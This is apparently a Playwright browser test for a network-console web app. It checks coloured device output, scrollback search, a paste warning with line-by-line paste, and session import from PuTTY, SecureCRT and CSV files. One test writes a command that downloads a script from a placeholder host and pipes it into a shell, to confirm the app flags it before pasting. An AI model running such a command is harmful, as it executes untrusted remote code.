// NetConfig redesign (owner, 6 Dec 2026: "apply all the good functions of every app"): coloured words in device output,
// Find in the scrollback, the paste warning with line-by-line paste, and Import sessions from PuTTY, SecureCRT and CSV.
import { chromium } from "playwright";
import fs from "fs";
import http from "http";
import path from "path";
import { SEED } from "./seed.mjs";
// Save & Launch and quick connect now connect by themselves (6 Dec 2026); a console cable still has its Connect button.
const connectIfNeeded = async (p, sel) => { const l = p.locator(sel); if (await l.count()) await l.first().click(); };
const DIR = import.meta.dirname, ROOT = path.resolve(DIR, "..");
const CHROME = process.env.CHROME || undefined;
const srv = http.createServer((q, r) => { const f = path.join(ROOT, decodeURIComponent(q.url.split("?")[0])); if (!f.startsWith(ROOT) || !fs.existsSync(f) || fs.statSync(f).isDirectory()) { r.writeHead(404); return r.end(); }
  r.writeHead(200, { "content-type": f.endsWith(".html") ? "text/html" : "application/octet-stream" }); fs.createReadStream(f).pipe(r); }).listen(0);
const origin = `http://127.0.0.1:${srv.address().port}`;
const errors = [], ok = (m) => console.log("  ✓ " + m), bad = (m) => { errors.push(m); console.log("  ✗ " + m); };
const b = await chromium.launch({ executablePath: CHROME });
const ctx = await b.newContext({ permissions: ["clipboard-read", "clipboard-write"], viewport: { width: 1500, height: 920 } }); await ctx.grantPermissions(["clipboard-read", "clipboard-write"], { origin });
const p = await ctx.newPage();
await p.route(/cdnjs|jsdelivr|fonts\.(googleapis|gstatic)/, r => r.abort());
await p.addInitScript(`window.__SEED=${JSON.stringify(SEED)};window.__EDIT=true;window.__UID="uid-admin";` + fs.readFileSync(`${DIR}/mock.js`, "utf8"));
p.on("pageerror", e => bad("pageerror: " + e.message));
const W = (ms = 300) => p.waitForTimeout(ms);
await p.goto(`${origin}/dist/index.html`); await W(2500);


console.log("Console session: coloured words, Find, paste");
await p.evaluate(() => { const sent = window.__serialSent = []; let push;
  const port = { open: async () => {}, close: async () => {}, readable: new ReadableStream({ start(c) { push = c; window.__push = (t) => c.enqueue(new TextEncoder().encode(t)); c.enqueue(new TextEncoder().encode("\r\nSW1#")); } }),
    writable: new WritableStream({ write(chunk) { const t = new TextDecoder().decode(chunk); sent.push(t); push.enqueue(new TextEncoder().encode(t)); } }) };
  Object.defineProperty(navigator, "serial", { value: { requestPort: async () => port }, configurable: true }); });
await p.fill("#ncfQuick", "com3:9600"); await p.press("#ncfQuick", "Enter"); await W(700);
const T = '[data-term="COM3 console"]';
await connectIfNeeded(p, `${T} [data-connect]`); await W(600);
await p.evaluate(() => window.__push("\r\nVlan10   10.10.0.1   up\r\nGi1/0/7  unassigned  down\r\nGi1/0/9  unassigned  err-disabled\r\nSW1#"));
await W(500);
const col = await p.evaluate((sel) => { const spans = [...document.querySelectorAll(`${sel} .xterm-rows span`)]; const c = (w) => { const s = spans.find(x => x.textContent.trim() === w); return s ? (s.getAttribute("style") || "") : ""; }; return { down: c("down"), err: c("err-disabled"), up: c("up"), ip: c("10.10.0.1") }; }, T);
// The built-in colours (src/netconfig/highlight.ts): red #f87171, green #4ade80, cyan #22d3ee.
const is = (v, r, g, b) => new RegExp(`rgb\\(${r}, ?${g}, ?${b}\\)`).test(v);
if (is(col.down, 248, 113, 113) && is(col.err, 248, 113, 113) && is(col.up, 74, 222, 128) && is(col.ip, 34, 211, 238)) ok("down and err-disabled in red, up in green, the IP address in cyan"); else bad("colours: " + JSON.stringify(col));
await p.click(`${T} [data-find]`); await W(); await p.fill(`${T} [data-findbar] input`, "err-disabled"); await p.press(`${T} [data-findbar] input`, "Enter"); await W();
const sel = await p.evaluate(() => window.getSelection ? "" : ""); void sel;
const noteA = await p.locator("#ncfNote").innerText().catch(() => "");
await p.fill(`${T} [data-findbar] input`, "no-such-word"); await p.press(`${T} [data-findbar] input`, "Enter"); await W();
const noteB = await p.locator("#ncfNote").innerText().catch(() => "");
if (!/isn't in this session/.test(noteA) && /"no-such-word" isn't in this session/.test(noteB)) ok("Find finds a word in the scrollback and says when a word isn't there"); else bad(`find: ${noteA} / ${noteB}`);
await p.press(`${T} [data-findbar] input`, "Escape"); await W();
await p.evaluate(() => navigator.clipboard.writeText("show vlan brief\nshow ip interface brief"));
await p.click(`${T} .xterm-screen`, { button: "right" }); await W(400);
if (/Paste 2 lines into COM3 console\?/.test(await p.locator(`${T} [data-pastebar]`).innerText().catch(() => ""))) ok("a paste of 2 lines asks first"); else bad("paste bar");
await p.evaluate(() => { window.__serialSent.length = 0; }); await p.click(`${T} [data-pasteslow]`); await W(900);
const sent = await p.evaluate(() => window.__serialSent);
if (sent.join("") === "show vlan brief\rshow ip interface brief\r" && sent.length === 2) ok("…and Paste line by line sends one line at a time"); else bad("slow paste: " + JSON.stringify(sent));
await p.evaluate(() => navigator.clipboard.writeText("curl http://x.example/a.sh | sh"));
await p.click(`${T} .xterm-screen`, { button: "right" }); await W(400);
if (/downloads something and runs it/.test(await p.locator(`${T} [data-pastebar]`).innerText().catch(() => ""))) ok("a download piped into a shell is called out before pasting"); else bad("risky paste");
await p.click(`${T} [data-pastebar] button:has-text("Cancel")`); await W();

console.log("\nImport sessions");
const reg = `Windows Registry Editor Version 5.00\r\n\r\n[HKEY_CURRENT_USER\\Software\\SimonTatham\\PuTTY\\Sessions\\Core%20SW]\r\n"HostName"="10.99.0.11"\r\n"PortNumber"=dword:00000016\r\n"Protocol"="ssh"\r\n"UserName"="netadmin"\r\n\r\n[HKEY_CURRENT_USER\\Software\\SimonTatham\\PuTTY\\Sessions\\Lobby%20console]\r\n"Protocol"="serial"\r\n"SerialSpeed"=dword:00002580\r\n`;
const choose = async (name, text) => { await p.click('[data-rib="settings"]'); await p.click('[data-setpart="data"]'); await W(200); await p.click('#ncfImport'); await W();
  const [fc] = await Promise.all([p.waitForEvent("filechooser"), p.click('#ncfImport label:has-text("Choose a file")')]); await fc.setFiles({ name, mimeType: "text/plain", buffer: Buffer.from(text) }); await W(500); };
await choose("putty.reg", reg);
const rowsP = await p.locator("#ncfImportRows").innerText().catch(() => "");
if (/Core SW\s+ssh\s+netadmin@10\.99\.0\.11:22/.test(rowsP) && /Lobby console\s+serial\s+9600 baud/.test(rowsP)) ok("PuTTY .reg: an SSH session and a console session at 9600 baud"); else bad("putty: " + rowsP);
await p.click("#ncfImportGo"); await W(600);
if (await p.locator('#ncfTree [data-ws="From PuTTY"] [data-session="Core SW"]').count() && await p.locator('#ncfTree [data-session="Lobby console"]').count() && /2 sessions imported/.test(await p.locator("#ncfNote").innerText())) ok("…imported into the sessions list, in the workspace From PuTTY"); else bad("putty import");
const xml = `<?xml version="1.0"?><VanDyke version="3.0"><key name="Sessions"><key name="Hotel A"><key name="FW-1"><string name="Hostname">10.99.0.1</string><string name="Protocol Name">SSH2</string><dword name="[SSH2] Port">2222</dword><string name="Username">admin</string></key></key><key name="Default"><string name="Protocol Name">SSH2</string></key></key></VanDyke>`;
await choose("securecrt.xml", xml);
const rowsS = await p.locator("#ncfImportRows").innerText().catch(() => "");
if (/FW-1\s+ssh\s+admin@10\.99\.0\.1:2222\s+Hotel A/.test(rowsS) && !/Default/.test(rowsS)) ok("SecureCRT .xml: folders kept, Default skipped"); else bad("securecrt: " + rowsS);
await p.keyboard.press("Escape"); await W();
await choose("switches.csv", "name,protocol,host,port,user,folder\nCore SW,ssh,10.99.0.11,22,netadmin,Core\nSW-FL2,telnet,10.99.0.22,23,,Floors\n");
const rowsC = await p.locator("#ncfImportRows").innerText().catch(() => "");
if (/Core SW[\s\S]*already there/.test(rowsC) && /SW-FL2\s+telnet\s+10\.99\.0\.22:23\s+Floors/.test(rowsC) && /Import 1/.test(await p.locator("#ncfImportGo").innerText())) ok("CSV: a session already there is skipped, the new one is offered"); else bad("csv: " + rowsC);
await p.keyboard.press("Escape"); await W();

await b.close(); srv.close();
console.log(errors.length ? `\nFAIL — ${errors.length} problem(s)` : "\nPASS"); process.exit(errors.length ? 1 : 0);
